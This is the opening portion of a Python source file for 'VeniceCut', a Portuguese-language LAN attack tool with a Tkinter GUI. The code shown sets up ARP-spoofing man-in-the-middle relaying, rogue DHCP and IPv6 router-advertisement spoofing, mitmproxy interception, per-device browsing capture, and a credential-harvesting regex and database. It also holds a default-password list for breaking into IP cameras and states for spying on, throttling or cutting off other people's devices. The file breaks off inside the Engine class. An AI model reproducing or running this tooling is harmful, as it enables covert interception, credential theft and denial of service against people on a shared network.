#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
VeniceCut 5.9.4 - controle de LAN (monolito Tkinter, abas)
Windows/Linux. Administrador. Npcap no Windows. ffmpeg no PATH para camera.
Requer vc_addon.py na mesma pasta para o proxy, e tv_control.py na mesma
pasta para identificacao mDNS e controle de TV/Cast (aba "TV / Cast").

5.9.4: coluna Modelo na tabela principal; identificacao de modelo bem mais
       ampla (UPnP/SNMP deixaram de ser pulados quando o aparelho mandava
       algum User-Agent HTTP; mDNS com TXT de Apple/Google/AirPlay; DHCP
       option 60); aba TV/Cast com deteccao Roku ECP + protocolo DIAL,
       controle remoto, lista/abertura de apps e "abrir YouTube"; varios
       vazamentos de memoria e de thread corrigidos; scan() protegido
       contra redes com prefixo gigante.
5.9.3: dominio em tempo real por SNI na conexao e na aba Navegacao;
       PTR e bloco de CDN como reserva; ficha com assinatura (sem reimpressao);
       relay sem deep copy; lote de envio 512 com veneno no mesmo socket.
"""

import os
import re
import csv
import sys
import json
import html
import time
import signal
import atexit
import hashlib
import queue
import base64
import shutil
import socket
import sqlite3
import sysconfig
import threading
import subprocess
import ipaddress
import argparse
import webbrowser
import urllib.parse

import tv_control
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime

import tkinter as tk
from tkinter import ttk, messagebox, simpledialog, filedialog

from scapy.all import (ARP, BOOTP, DHCP, DNS, DNSQR, DNSRR, Ether, ICMP,
                       ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, ICMPv6ND_RA,
                       ICMPv6NDOptPrefixInfo, ICMPv6NDOptSrcLLAddr,
                       IP, IPv6, Raw, TCP, UDP, conf, get_if_addr, get_if_hwaddr,
                       get_if_list, getmacbyip, sendp, sniff, sr1, srp, srp1,
                       PcapWriter)

conf.verb = 0
try:
    conf.use_pcap = True
except Exception:
    pass

try:
    from PIL import Image, ImageTk
    PIL_OK = True
except Exception:
    PIL_OK = False

try:
    from mitmproxy import options, http
    from mitmproxy.tools.dump import DumpMaster
    MITM_OK = True
except Exception:
    MITM_OK = False

VERSAO = "5.9.4"
IS_WIN = os.name == "nt"
IS_LINUX = sys.platform.startswith("linux")
CNW = 0x08000000 if IS_WIN else 0

# Empacotado com PyInstaller (--onefile): sys.executable E o proprio
# venicut.exe, nao um python.exe, e __file__ aponta pra dentro da pasta
# temporaria de extracao (_MEIPASS), que suma quando o programa fecha -
# salvar banco/log/config ali seria perder tudo a cada execucao. BASE
# tem que ser a pasta de verdade onde o .exe mora.
FROZEN = bool(getattr(sys, "frozen", False))
BASE = os.path.dirname(sys.executable) if FROZEN else os.path.dirname(os.path.abspath(__file__))
DB = os.path.join(BASE, "venicut.db")
REPORT = os.path.join(BASE, "relatorio.html")
HAR = os.path.join(BASE, "captura.har")
PCAP = os.path.join(BASE, "captura.pcap")
URLS = os.path.join(BASE, "proxy_urls.jsonl")
ADDON = os.path.join(BASE, "vc_addon.py")
CREDS_CSV = os.path.join(BASE, "credenciais.csv")
CONFIG = os.path.join(BASE, "venicut.cfg")
# Estado minimo (quem esta "em tratamento", modo de roteamento, RA ligado)
# gravado a cada poucos segundos - ver Engine._estado_loop()/shutdown() e
# vc_watchdog.py. E o que permite restaurar a rede mesmo se o processo
# principal morrer sem rodar seu proprio shutdown() (kill -9/taskkill /F).
ESTADO_WATCHDOG = os.path.join(BASE, "vc_estado.json")
WATCHDOG_SCRIPT = os.path.join(BASE, "vc_watchdog.py")

FAKE_MAC = "02:00:00:00:00:01"
BRD = "ff:ff:ff:ff:ff:ff"
MC6 = "33:33:00:00:00:01"
HOTSPOT = "192.168.137."

LOTE_ENVIO = 512
TTL_SNI = 900
TTL_PTR = 600
PORTAL_HTML = os.path.join(BASE, "portal.html")
PORTAL_HTML_PADRAO = ("<html><meta name=viewport content='width=device-width'>"
                      "<body style='font:20px sans-serif;padding:30px'>"
                      "<h1>Clique para continuar</h1><a href='{{INTENT}}'>"
                      "abrir</a></body></html>")
PROBES_PORTAL = (
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "connectivitycheck.platform.hicloud.com",
    "connect.rom.miui.com",
    "captive.apple.com",
    "detectportal.firefox.com",
    "dns.msftncsi.com",
    "www.msftconnecttest.com",
    "clients3.google.com",
    "connectivitycheck.googleapis.com",
    "nmcheck.gnome.org",
    "network-test.debian.org",
)

CAMINHOS_CAM = ("/cam/realmonitor?channel=1&subtype=0",
                "/Streaming/Channels/101", "/Streaming/Channels/1",
                "/h264/ch1/main/av_stream", "/videoMain", "/videostream.cgi",
                "/live/ch0", "/live/ch00_0", "/11", "/live", "/stream1", "/")

APPS = {
    "Instagram": (("instagram.com", "cdninstagram.com", "ig.me", "fbcdn.net"), ()),
    "WhatsApp": (("whatsapp.net", "whatsapp.com", "wa.me", "fbcdn.net"),
                 (5222, 5223, 4244, 3478)),
    "Facebook": (("facebook.com", "fbcdn.net", "fb.com", "messenger.com"), ()),
    "TikTok": (("tiktok.com", "tiktokv.com", "tiktokcdn.com", "byteoversea.com",
                "musical.ly"), ()),
    "YouTube": (("youtube.com", "youtu.be", "ytimg.com", "googlevideo.com",
                 "youtubei.googleapis.com"), ()),
    "Netflix": (("netflix.com", "nflxvideo.net", "nflximg.net", "nflxext.com"), ()),
    "Telegram": (("telegram.org", "t.me", "telesco.pe", "cdn-telegram.org"), (5222,)),
    "X/Twitter": (("twitter.com", "x.com", "twimg.com", "t.co"), ()),
    "Spotify": (("spotify.com", "scdn.co", "spotifycdn.com"), ()),
    "Discord": (("discord.com", "discordapp.com", "discord.gg"), ()),
}

RUIDO = ("gstatic", "googleapis", "google-analytics", "googletagmanager",
         "doubleclick", "googlesyndication", "pagead2", "adservice.google",
         "amazon-adsystem", "adsystem", "adnxs", "rubiconproject", "pubmatic",
         "criteo", "taboola", "outbrain", "scorecardresearch", "quantserve",
         "moatads", "smartadserver", "casalemedia", "3lift", "1rx.io",
         "facebook.com", "fbcdn", "akamai", "fastly", "sentry", "segment.io",
         "amplitude", "hotjar", "clarity.ms", "bing.com", "msftncsi",
         "connectivitycheck", "mzstatic", "aaplimg", "googlehosted",
         "measurement-lab", "measurementlab", "adtrafficquality",
         "app-measurement", "clients4.google", "apple.com", "icloud",
         "gvt1.com", "gvt2.com", "ntp", "time.windows", "time.apple",
         "mtalk.google", "push.apple", "csi.gstatic", "ggpht", "ytimg",
         "googlevideo", "gstatic.com", "googleusercontent")

BLOCO_NOMES = [
    ("31.13.64.0/18", "instagram/facebook"),
    ("157.240.0.0/16", "instagram/facebook"),
    ("142.250.0.0/15", "google"),
    ("172.217.0.0/16", "google"),
    ("216.58.0.0/16", "google"),
    ("142.251.0.0/16", "google"),
    ("104.16.0.0/13", "cloudflare"),
    ("151.101.0.0/16", "fastly"),
    ("23.32.0.0/11", "akamai"),
    ("13.32.0.0/15", "amazon"),
    ("18.0.0.0/8", "amazon"),
    ("54.0.0.0/8", "amazon"),
]

_REDES_NOME = []
for _r, _n in BLOCO_NOMES:
    try:
        _REDES_NOME.append((ipaddress.ip_network(_r), _n))
    except Exception:
        pass

OUIS = {
    "00:1a:8c": "Intelbras", "00:1f:5b": "Intelbras", "0c:11:05": "Intelbras",
    "3c:ef:8c": "Intelbras", "ec:1b:bd": "Intelbras", "00:0e:8f": "Intelbras",
    "00:12:12": "Dahua", "bc:32:5f": "Dahua", "4c:11:bf": "Dahua",
    "e0:50:8b": "Dahua", "00:18:ae": "Hikvision", "44:19:b6": "Hikvision",
    "c0:56:e3": "Hikvision", "bc:ad:28": "Hikvision", "00:1d:ec": "Hikvision",
    "00:1e:c0": "Xiaomi", "28:6c:07": "Xiaomi", "34:ce:00": "Xiaomi",
    "64:09:80": "Xiaomi", "f0:b4:29": "Xiaomi", "00:9e:c8": "Xiaomi",
    "50:8f:4c": "Xiaomi", "00:1b:63": "Apple", "3c:07:54": "Apple",
    "a4:83:e7": "Apple", "f0:18:98": "Apple", "dc:2b:2a": "Apple",
    "00:26:bb": "Apple", "00:0d:93": "Apple", "00:1c:b3": "Apple",
    "00:25:00": "Apple", "68:ab:1e": "Apple", "00:1e:c2": "Apple",
    "00:23:df": "Apple", "00:26:08": "Apple", "00:1e:58": "Samsung",
    "34:23:ba": "Samsung", "78:1f:db": "Samsung", "8c:77:12": "Samsung",
    "00:12:fb": "Samsung", "00:1c:62": "LG", "58:a2:b5": "LG",
    "c8:08:e9": "LG", "00:1a:8a": "Sony", "00:24:be": "Sony",
    "50:3d:d1": "TP-Link", "a0:40:a0": "TP-Link", "ec:08:6b": "TP-Link",
    "f4:f2:6d": "TP-Link", "00:1d:0f": "TP-Link", "c4:e9:84": "TP-Link",
    "00:1b:21": "Intel", "3c:97:0e": "Intel", "8c:16:45": "Intel",
    "34:13:e8": "Intel", "a4:bb:6d": "Intel", "f8:59:71": "Intel",
    "00:1f:3c": "Intel", "00:21:6a": "Intel", "00:24:d7": "Intel",
    "00:27:10": "Intel", "00:1e:64": "Intel", "00:22:fb": "Intel",
    "00:23:14": "Intel", "00:23:15": "Intel", "00:24:d6": "Intel",
    "00:0c:29": "VMware", "08:00:27": "VirtualBox", "00:50:56": "VMware",
    "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi",
    "24:6f:28": "Espressif", "30:ae:a4": "Espressif", "84:f3:eb": "Espressif",
    "00:17:88": "Philips Hue", "00:24:e4": "Amazon", "74:c2:46": "Amazon",
    "44:65:0d": "Amazon", "00:1a:11": "Google", "f4:f5:d8": "Google",
    "54:60:09": "Google", "00:0e:58": "Sonos", "5c:aa:fd": "Sonos",
    "00:04:4b": "NVIDIA", "00:1c:42": "Parallels", "00:15:5d": "Hyper-V",
    "00:03:93": "Motorola", "40:4e:36": "Motorola", "00:0c:41": "Cisco",
    "00:1a:a1": "Cisco", "00:1e:14": "Cisco", "00:25:9c": "Cisco",
    "00:e0:4c": "Realtek", "52:54:00": "QEMU", "00:1b:44": "SanDisk",
    "00:11:32": "Synology", "00:11:d9": "TiVo", "00:22:6b": "Nintendo",
    "98:b6:e9": "Nintendo", "00:09:bf": "Nintendo", "00:1f:32": "Roku",
    "b0:a7:37": "Roku", "cc:6d:a0": "Roku",
}

CREDS_CAM = [("admin", "admin"), ("admin", ""), ("admin", "12345"),
             ("admin", "admin123"), ("admin", "123456"), ("admin", "senha"),
             ("admin", "intelbras"), ("root", "root"), ("admin", "Admin123"),
             ("admin", "1234"), ("admin", "888888"), ("admin", "hikvision"),
             ("admin", "pass"), ("admin", "9999"), ("user", "user")]

ESTADOS = {"ok": "livre", "spy": "espiando", "limited": "limitado",
           "blocked": "BLOQUEADO", "cut": "cortado", "kicked": "expulso"}

RE_CRED = re.compile(r"(user|usuario|login|email|mail|pass|senha|pwd|password)=", re.I)


# ------------------------------------------------------------------ rede
_MAC_RE = re.compile(r"^([0-9a-f]{2}[:-]){5}[0-9a-f]{2}$")
_BCAST = "ff:ff:ff:ff:ff:ff"
_MAC_PLACEHOLDER = "02:00:00:00:00:02"
_CFLAGS = 0x08000000
_VPN_PAT = ("radmin", "nordlynx", "nordvpn", "openvpn", "tap-windows", "teredo",
            "tunnel", "isatap", "loopback", "vethernet", "wsl", "docker",
            "vmware", "virtualbox", "hyper-v", "bluetooth")

GW_MAC_OK = False
GW_ESCOLHIDO = None
DIAG = None


def _ps(script, timeout=12):
    try:
        return subprocess.run(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", script],
            capture_output=True, text=True, errors="replace", timeout=timeout,
            creationflags=_CFLAGS).stdout
    except Exception:
        return ""


def _adaptadores():
    out = _ps("Get-NetAdapter | ForEach-Object { \"$($_.Name)`t$($_.InterfaceDescription)\" }")
    res = {}
    for linha in out.splitlines():
        p = linha.split("\t")
        if len(p) >= 2:
            res[p[0].strip()] = p[1].strip().lower()
    return res


def _e_vpn(alias, desc):
    alvo = f"{alias.lower()} {desc}"
    return any(p in alvo for p in _VPN_PAT)


def _local_ip_for(gw_ip):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2)
        s.connect((gw_ip, 53))
        ip = s.getsockname()[0]
        s.close()
        return None if ip.startswith("127.") else ip
    except Exception:
        return None


def _vivo(gw):
    if not gw or not _local_ip_for(gw):
        return False
    return resolve_gw_mac(gw, tentativas=2) is not None


def _candidatos_subnet():
    ip = _local_ip_for("1.1.1.1") or _local_ip_for("8.8.8.8")
    if not ip:
        try:
            out = subprocess.run(["ipconfig"], capture_output=True, text=True, errors="replace",
                                 timeout=8, creationflags=_CFLAGS).stdout
            for linha in out.splitlines():
                m = re.search(r"IPv4[^:]*:\s*(\d+\.\d+\.\d+\.\d+)", linha)
                if m and not m.group(1).startswith(("26.", "10.8.", "172.2")):
                    ip = m.group(1)
                    break
        except Exception:
            return []
    if not ip:
        return []
    base = ip.rsplit(".", 1)[0]
    return [f"{base}.{n}" for n in (1, 254, 250, 2, 253)]


def _gateway_ip():
    ad = _adaptadores()

    def fisico(alias):
        return not _e_vpn(alias, ad.get(alias, ""))

    out = _ps("Get-NetRoute -DestinationPrefix '0.0.0.0/0' | Sort-Object RouteMetric | "
              "ForEach-Object { \"$($_.NextHop)`t$($_.InterfaceAlias)\" }")
    rotas = []
    for linha in out.splitlines():
        p = linha.split("\t")
        if len(p) >= 2 and re.match(r"^\d+\.\d+\.\d+\.\d+$", p[0].strip()) and p[0].strip() != "0.0.0.0":
            rotas.append((p[0].strip(), p[1].strip()))

    if DIAG:
        DIAG(f"rotas default lidas: {rotas}")

    for gw, alias in rotas:
        if fisico(alias) and _vivo(gw):
            if DIAG:
                DIAG(f"gateway escolhido pela rota fisica: {gw} via {alias}")
            return gw

    out = _ps("Get-NetIPConfiguration | ForEach-Object { $_.IPv4DefaultGateway.NextHop }")
    for linha in out.splitlines():
        ip = linha.strip()
        if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip) and ip != "0.0.0.0" and _vivo(ip):
            rotas.append((ip, ""))

    for gw, _alias in rotas:
        if _vivo(gw):
            if DIAG:
                DIAG(f"gateway escolhido (2a passada): {gw}")
            return gw

    try:
        out = subprocess.run(["route", "print", "-4", "0.0.0.0"], capture_output=True,
                             text=True, errors="replace", timeout=8, creationflags=_CFLAGS).stdout
        for linha in out.splitlines():
            m = re.match(r"\s*0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)\s+(\d+\.\d+\.\d+\.\d+)", linha)
            if m and m.group(1) != "0.0.0.0" and m.group(2) != "0.0.0.0" and _vivo(m.group(1)):
                if DIAG:
                    DIAG(f"gateway escolhido pela tabela route: {m.group(1)}")
                return m.group(1)
    except Exception:
        pass

    for cand in _candidatos_subnet():
        if _vivo(cand):
            if DIAG:
                DIAG(f"gateway escolhido por varredura de candidatos: {cand}")
            return cand
    if DIAG:
        DIAG("NENHUM gateway respondeu")
    return None


def iface_for_ip(ip):
    try:
        for i in get_if_list():
            try:
                if get_if_addr(i) == ip:
                    return i
            except Exception:
                continue
    except Exception:
        pass
    return None


def resolve_gw_mac(gw, tentativas=8, iface=None):
    if not gw:
        return None
    try:
        m = getmacbyip(gw)
        if m and m != _BCAST:
            if DIAG:
                DIAG(f"MAC do gateway veio da cache: {m}")
            return m.lower()
    except Exception:
        pass

    def _arp_a():
        try:
            out = subprocess.run(["arp", "-a", gw], capture_output=True, text=True, errors="replace",
                                 timeout=6, creationflags=_CFLAGS).stdout
            for linha in out.splitlines():
                p = linha.split()
                if len(p) >= 2 and p[0] == gw and re.match(r"^([0-9a-fA-F]{2}[-:]){5}", p[1]):
                    mm = p[1].lower().replace("-", ":")
                    if mm != _BCAST:
                        return mm
        except Exception:
            pass
        return None

    m = _arp_a()
    if m:
        if DIAG:
            DIAG(f"MAC do gateway veio do arp -a: {m}")
        return m

    lip = _local_ip_for(gw)
    ifc = iface or (iface_for_ip(lip) if lip else None)
    if DIAG:
        DIAG(f"ARP para o gateway: ip_local={lip} iface={ifc}")

    for i in range(tentativas):
        try:
            subprocess.run(["ping", "-n", "1", "-w", "700", gw],
                           capture_output=True, timeout=3, creationflags=_CFLAGS)
        except Exception:
            pass
        try:
            if ifc:
                resp, _ = srp(Ether(dst=_BCAST) / ARP(pdst=gw), timeout=2, verbose=0, iface=ifc)
            else:
                resp, _ = srp(Ether(dst=_BCAST) / ARP(pdst=gw), timeout=2, verbose=0)
            for _s, r in resp:
                mm = r[ARP].hwsrc.lower()
                if mm != _BCAST:
                    if DIAG:
                        DIAG(f"MAC do gateway veio por ARP ativo (tentativa {i + 1}): {mm}")
                    return mm
            if DIAG:
                DIAG(f"ARP ativo sem resposta (tentativa {i + 1}/{tentativas})")
        except Exception as e:
            if DIAG:
                DIAG(f"erro no ARP ativo: {e}")
        m = getmacbyip(gw) or _arp_a()
        if m:
            return m.lower().replace("-", ":")
        time.sleep(0.4)
    if DIAG:
        DIAG("MAC do gateway NAO resolvido")
    return None


def mac_gateway(a=None, b=None):
    global GW_MAC_OK, GW_ESCOLHIDO
    gw_ip = manual = iface = None
    for v in (a, b):
        if not v:
            continue
        s = str(v).strip()
        if _MAC_RE.match(s.lower().replace("-", ":")):
            manual = s.lower().replace("-", ":")
        elif re.match(r"^\d+\.\d+\.\d+\.\d+$", s):
            gw_ip = s
        else:
            iface = s

    if manual:
        GW_MAC_OK = True
        GW_ESCOLHIDO = gw_ip or _gateway_ip()
        if DIAG:
            DIAG(f"MAC do gateway informado na mao: {manual}")
        return manual

    gw = None
    if gw_ip and _vivo(gw_ip):
        gw = gw_ip
    else:
        if gw_ip:
            print(f"[i] {gw_ip} nao responde ARP, detectando gateway real...")
            if DIAG:
                DIAG(f"{gw_ip} nao responde ARP, detectando gateway real")
        gw = _gateway_ip()

    if not gw:
        GW_ESCOLHIDO = gw_ip
        print("[!] Nenhum gateway fisico respondeu (VPN ativa? Wi-Fi desligado?).")
        return None

    GW_ESCOLHIDO = gw
    print(f"[i] Gateway: {gw}")
    if DIAG:
        DIAG(f"gateway definido: {gw}")
    mac = resolve_gw_mac(gw, iface=iface)
    if mac:
        GW_MAC_OK = True
        lip = _local_ip_for(gw)
        print(f"[i] MAC do gateway: {mac}")
        if lip:
            print(f"[i] Interface local: {lip}")
        return mac

    print(f"\n[!] ARP mudo para {gw}.")
    print("--- tabela ARP ---")
    try:
        tabela = subprocess.run(["arp", "-a"], capture_output=True, text=True, errors="replace",
                                timeout=8, creationflags=_CFLAGS).stdout
        print(tabela)
        if DIAG:
            DIAG("tabela ARP no momento da falha:\n" + tabela)
    except Exception as e:
        print(e)
    print("------------------")
    try:
        resp = input("MAC do gateway (ENTER = seguir sem relay ARP): ").strip()
    except EOFError:
        resp = ""
    resp = resp.lower().replace("-", ":")
    if _MAC_RE.match(resp):
        GW_MAC_OK = True
        return resp

    print("[i] Modo degradado: firewall bloqueia, relay ARP desligado.")
    GW_MAC_OK = False
    return _MAC_PLACEHOLDER


def admin_ok():
    try:
        import ctypes
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def run(cmd, timeout=20):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, errors="replace", timeout=timeout,
                              creationflags=CNW)
    except Exception:
        return None


def norm(m):
    return (m or "").lower().replace("-", ":")


def mac_valido(m):
    return bool(re.match(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", norm(m)))


def vendor(mac):
    return OUIS.get(norm(mac)[:8], "")


def dominio_limpo(txt):
    s = (txt or "").strip().lower()
    s = re.sub(r"^[a-z][a-z0-9+.\-]*://", "", s)
    s = s.split("/")[0]
    s = s.split(":")[0]
    s = s.split("?")[0]
    return s.strip(".")


def portas(ip, lista=(80, 443, 554, 8000, 8080, 37777, 5000, 22, 23, 161,
                      8060, 8008, 8009)):
    abertas = []
    for p in lista:
        try:
            with socket.socket() as s:
                s.settimeout(0.35)
                if s.connect_ex((ip, p)) == 0:
                    abertas.append(p)
        except Exception:
            pass
    return abertas


def reverse_dns(ip):
    # setdefaulttimeout() muda o timeout padrao de TODO socket do processo,
    # pra sempre - sem o finally pra devolver o valor de antes, a primeira
    # identificacao de aparelho (acontece sozinha em todo scan) deixava
    # qualquer outro socket do programa sem timeout proprio (portal HTTP
    # keep-alive, stream de camera, etc) com so 1s dali em diante, causando
    # quebras intermitentes sem relacao nenhuma com DNS reverso.
    anterior = socket.getdefaulttimeout()
    try:
        socket.setdefaulttimeout(1.0)
        n = socket.gethostbyaddr(ip)[0]
        return n.split(".")[0][:40] if n else ""
    except Exception:
        return ""
    finally:
        socket.setdefaulttimeout(anterior)


def netbios(ip):
    try:
        r = run(["nbtstat", "-A", ip], 5)
        if not r:
            return ""
        m = re.search(r"^\s*([A-Za-z0-9_\-]{1,15})\s+<00>\s+UNIQUE", r.stdout or "", re.M)
        return m.group(1) if m else ""
    except Exception:
        return ""


def mdns_nome(ip, mac=None):
    try:
        rev = ".".join(reversed(ip.split("."))) + ".in-addr.arpa"
        consulta = UDP(sport=5353, dport=5353) / DNS(id=0, qd=DNSQR(qname=rev, qtype="PTR"))
        if mac:
            r = srp1(Ether(dst=mac) / IP(dst=ip) / consulta, timeout=1.5, verbose=0)
        else:
            r = sr1(IP(dst=ip) / consulta, timeout=1.5, verbose=0)
        if r and r[DNS].ancount:
            nome = r[DNS].an.rdata
            if isinstance(nome, bytes):
                nome = nome.decode("utf-8", "ignore")
            return str(nome).split(".")[0][:40]
    except Exception:
        pass
    return ""


def upnp_desc(ip):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(1.2)
        msg = (b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
               b'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n')
        s.sendto(msg, (ip, 1900))
        dados, _ = s.recvfrom(2048)
        s.close()
        m = re.search(rb"LOCATION:\s*(\S+)", dados, re.I)
        if not m:
            return "", ""
        import urllib.request
        with urllib.request.urlopen(m.group(1).decode(), timeout=2) as r:
            xml = r.read(30000).decode("utf-8", "ignore")
        fn = re.search(r"<friendlyName>(.*?)</friendlyName>", xml, re.S)
        md = re.search(r"<modelName>(.*?)</modelName>", xml, re.S)
        return (fn.group(1).strip()[:40] if fn else "",
                md.group(1).strip()[:40] if md else "")
    except Exception:
        return "", ""


def snmp_sysdescr(ip, mac=None):
    try:
        consulta = (UDP(sport=50000, dport=161) /
                    Raw(bytes.fromhex("302902010104067075626c6963a01c020400000001"
                                      "020100020100300e300c06082b060102010101000500")))
        if mac:
            r = srp1(Ether(dst=mac) / IP(dst=ip) / consulta, timeout=1.2, verbose=0)
        else:
            r = sr1(IP(dst=ip) / consulta, timeout=1.2, verbose=0)
        if r and Raw in r:
            for a in re.findall(rb"[ -~]{8,}", bytes(r[Raw].load)):
                if len(a) > 8:
                    return a.decode("latin-1")[:60]
    except Exception:
        pass
    return ""


def modelo_por_ua(ua):
    if not ua:
        return ""
    regras = (("iPhone", "iPhone"), ("iPad", "iPad"), ("SM-", "Samsung"),
              ("MOT-", "Motorola"), ("moto ", "Motorola"), ("Redmi", "Xiaomi"),
              ("POCO", "Xiaomi"), ("Pixel", "Google Pixel"), ("Roku", "Roku"),
              ("BRAVIA", "Sony TV"), ("AFT", "Fire TV"), ("CrKey", "Chromecast"),
              ("Windows NT", "PC Windows"), ("Macintosh", "Mac"),
              ("PlayStation", "PlayStation"), ("Xbox", "Xbox"),
              ("Android TV", "Android TV"), ("Linux; Android", "Android"))
    for chave, nome in regras:
        if chave.lower() in ua.lower():
            return nome
    return ""


def eh_ruido(host):
    return any(r in host for r in RUIDO)


def link_local(mac):
    try:
        b = bytes.fromhex(norm(mac).replace(":", ""))
        eui = bytes([b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]])
        return "fe80::" + ":".join("%x" % (eui[i] << 8 | eui[i + 1])
                                   for i in range(0, 8, 2))
    except Exception:
        return "fe80::1"


def porta_livre(inicio=8080, fim=8120):
    for p in range(inicio, fim):
        s = socket.socket()
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind(("0.0.0.0", p))
            s.close()
            return p
        except Exception:
            try:
                s.close()
            except Exception:
                pass
    return None


def cfg_ler():
    try:
        with open(CONFIG, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def cfg_gravar(dados):
    try:
        atual = cfg_ler()
        atual.update(dados)
        with open(CONFIG, "w", encoding="utf-8") as f:
            json.dump(atual, f)
    except Exception:
        pass


# ------------------------------------------------------------------ banco
def db_init():
    for _ in range(2):
        try:
            c = sqlite3.connect(DB, timeout=6)
            c.execute("CREATE TABLE IF NOT EXISTS eventos(ts TEXT, ip TEXT, mac TEXT, tipo TEXT, detalhe TEXT)")
            c.execute("CREATE TABLE IF NOT EXISTS sites(ts TEXT, ip TEXT, mac TEXT, host TEXT, url TEXT, ruido INT)")
            c.execute("CREATE TABLE IF NOT EXISTS creds(ts TEXT, ip TEXT, mac TEXT, tipo TEXT, dado TEXT)")
            c.commit()
            c.close()
            return
        except sqlite3.DatabaseError:
            try:
                if os.path.exists(DB):
                    os.replace(DB, DB + ".quebrado")
            except Exception:
                try:
                    os.remove(DB)
                except Exception:
                    pass


def db_add(tipo, ip="", mac="", detalhe=""):
    try:
        c = sqlite3.connect(DB, timeout=6)
        c.execute("INSERT INTO eventos VALUES(?,?,?,?,?)",
                  (datetime.now().isoformat(" ", "seconds"), ip, mac, tipo, detalhe))
        c.commit()
        c.close()
    except Exception:
        pass


def db_site(ip, mac, host, url, ruido):
    try:
        c = sqlite3.connect(DB, timeout=6)
        c.execute("INSERT INTO sites VALUES(?,?,?,?,?,?)",
                  (datetime.now().isoformat(" ", "seconds"), ip, mac, host, url,
                   1 if ruido else 0))
        c.commit()
        c.close()
    except Exception:
        pass


def db_cred(ip, mac, tipo, dado):
    try:
        c = sqlite3.connect(DB, timeout=6)
        c.execute("INSERT INTO creds VALUES(?,?,?,?,?)",
                  (datetime.now().isoformat(" ", "seconds"), ip, mac, tipo, dado))
        c.commit()
        c.close()
    except Exception:
        pass


# ------------------------------------------------------------------ modelo
@dataclass
class Device:
    ip: str
    mac: str
    vendor: str = ""
    modelo: str = ""
    hostname: str = ""
    dhcp_name: str = ""
    apelido: str = ""
    ua: str = ""
    cert: str = ""
    state: str = "ok"
    limit_kbps: int = 0
    ports: list = field(default_factory=list)
    sites: list = field(default_factory=list)
    creds: list = field(default_factory=list)
    conexoes: list = field(default_factory=list)
    up: int = 0
    down: int = 0
    first_seen: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    # balde de token do limitador de velocidade (ver Engine._relay): o
    # New-NetQosPolicy do Windows so pega trafego que passa pela pilha
    # TCP/IP normal, e o pacote aqui esta sendo reinjetado direto por um
    # socket L2 (Npcap), que nao passa pelo QoS Packet Scheduler - entao
    # sem isto "Limitar" nao limitava nada de verdade no modo relay python.
    _bal: float = 0.0
    _bal_ts: float = field(default_factory=time.time)


# ------------------------------------------------------------------ shaper
class Shaper:
    def __init__(self, iface):
        self.iface = iface
        self.aplicados = set()

    def limitar(self, ip, kbit):
        self.limpar(ip)
        if kbit <= 0:
            return
        if IS_WIN:
            run(["powershell", "-NoProfile", "-Command",
                 f"New-NetQosPolicy -Name VC_{ip.replace('.', '_')} "
                 f"-IPDstPrefixMatchCondition {ip}/32 "
                 f"-ThrottleRateActionBitsPerSecond {kbit * 1000}"])
        elif IS_LINUX:
            run(["tc", "qdisc", "add", "dev", self.iface, "root", "handle", "1:",
                 "htb", "default", "10"])
            run(["tc", "class", "add", "dev", self.iface, "parent", "1:",
                 "classid", "1:10", "htb", "rate", f"{kbit}kbit"])
            run(["tc", "filter", "add", "dev", self.iface, "protocol", "ip",
                 "parent", "1:", "prio", "1", "u32", "match", "ip", "dst", ip,
                 "flowid", "1:10"])
        self.aplicados.add(ip)

    def limpar(self, ip):
        if ip not in self.aplicados:
            return
        if IS_WIN:
            run(["powershell", "-NoProfile", "-Command",
                 f"Remove-NetQosPolicy -Name VC_{ip.replace('.', '_')} -Confirm:$false"])
        elif IS_LINUX:
            run(["tc", "qdisc", "del", "dev", self.iface, "root"])
        self.aplicados.discard(ip)

    def parar(self):
        for ip in list(self.aplicados):
            self.limpar(ip)


# ------------------------------------------------------------------ engine
class Engine:
    def __init__(self, iface, iface_name, my_ip, my_mac, gw_ip, gw_mac, modo_fwd="auto"):
        self.iface = iface
        self.iface_name = iface_name
        self.my_ip = my_ip
        self.my_mac = norm(my_mac)
        self.gw_ip = gw_ip
        self.gw_mac = norm(gw_mac)
        self.hotspot = my_ip.startswith(HOTSPOT)
        self.devices = {}
        self.lock = threading.RLock()
        self.stop = False
        self.log = []
        self.shaper = Shaper(iface_name)
        self.modo_fwd = "python" if self.hotspot else modo_fwd
        self.scanning = False
        self.site_log = []
        self.cred_log = []
        self.blacklist = set()
        self.apps_ativos = {}
        self.portas_app = set()
        self._cool = {}
        self._reforco = {}
        self._oui_cache = {}
        self._diag_cool = {}
        self._erro_cool_map = {}
        self.nomes_ip = {}
        self.sni_nomes = {}
        self.ptr_nomes = {}
        self.ptr_curso = set()
        self.pkts = 0
        self.bytes = 0
        self.fwd_pkts = 0
        self.perdidos = 0
        self.sinkhole = 0
        self.arp_ok = 0
        self.arp_falhou = 0
        self._arp_ok_ip = {}
        self._arp_falhou_ip = {}
        self._gw_ll = None
        self.sniff_ok = False
        self.sniff_on = False
        self.sniff_th = None
        self.modo_forte = False
        self.dhcp_rogue = False
        self.ra_ativo = False
        self._ra_th = None
        self._ip_seq = 200
        self.pcap_writer = None
        self.cam_streams = {}
        self.bloqueados_fw = set()
        self.v6_bloqueados = {}
        self._fwd_cortado = False
